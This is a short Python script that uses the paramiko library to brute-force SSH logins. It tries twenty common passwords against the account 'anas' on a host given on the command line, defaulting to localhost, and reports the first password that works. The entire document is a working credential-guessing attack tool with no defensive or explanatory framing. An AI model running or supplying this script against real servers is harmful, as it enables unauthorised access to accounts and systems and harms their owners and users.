import paramiko, sys

target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
user = "anas"
passwords = ["1234","admin","root","password","toor","azerty","qwerty","000000",
             "test","hello","letmein","welcome","iloveyou","dragon","monkey",
             "sunshine","princess","football","123456","abc123"]

print(f"Brute forcing SSH on {target} as '{user}'...")
for pw in passwords:
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(target, port=22, username=user, password=pw,
                  timeout=5, auth_timeout=5, banner_timeout=5,
                  allow_agent=False, look_for_keys=False)
        print(f"[+] SUCCESS: {pw}"); break
    except paramiko.AuthenticationException:
        print(f"[-] failed: {pw}")
    except Exception as ex:
        print(f"[!] {pw}: {ex}")
    finally:
        c.close()
print("Done.")